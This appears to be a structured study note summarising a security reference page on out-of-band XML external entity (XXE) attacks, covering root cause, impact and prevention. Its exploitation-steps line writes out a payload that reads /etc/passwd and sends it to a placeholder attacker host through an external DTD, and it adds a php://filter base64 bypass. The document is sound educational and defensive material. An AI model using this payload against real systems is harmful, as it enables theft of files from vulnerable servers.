# Extracted: Invicti OOB XXE
Source: 08-invicti-oob-xxe.md | https://www.invicti.com/learn/out-of-band-xml-external-entity-oob-xxe

- Vuln type / sub-variant: out-of-band XXE (vs blind) - exfil via attacker HTTP server using inline + external DTD parameter entities.
- Target type: app vulnerable to XXE where output not shown (uploaded XML content not displayed).
- Recon signal: no direct response; need an attacker-controlled HTTP server to host DTD + receive callbacks.
- Root cause: external entity resolution; app fetches attacker DTD.
- Exploitation steps: inline DOCTYPE defines `%file`=/etc/passwd + `%dtd SYSTEM "http://bad/evil.dtd"` then `%dtd;`; evil.dtd defines `%all "<!ENTITY send SYSTEM 'http://bad/?collect=%file;'>" %all;`; body `<data>&send;</data>` -> attacker logs the request, reconstructs file.
- Bypasses: URL format limits binary/newline files -> use php://filter base64.
- Impact: sensitive data exfiltration (primary OOB goal; in-band also does DoS/SSRF).
- Bounty: n/a (reference).
- Lesson: OOB XXE = one channel in (HTTP request), another channel out (attacker DTD host); terminology - OOB uses a callback channel, "blind" reconstructs from behavior/errors alone. Prevent by disabling external DTDs; if needed, at least disable external entities within external DTDs.
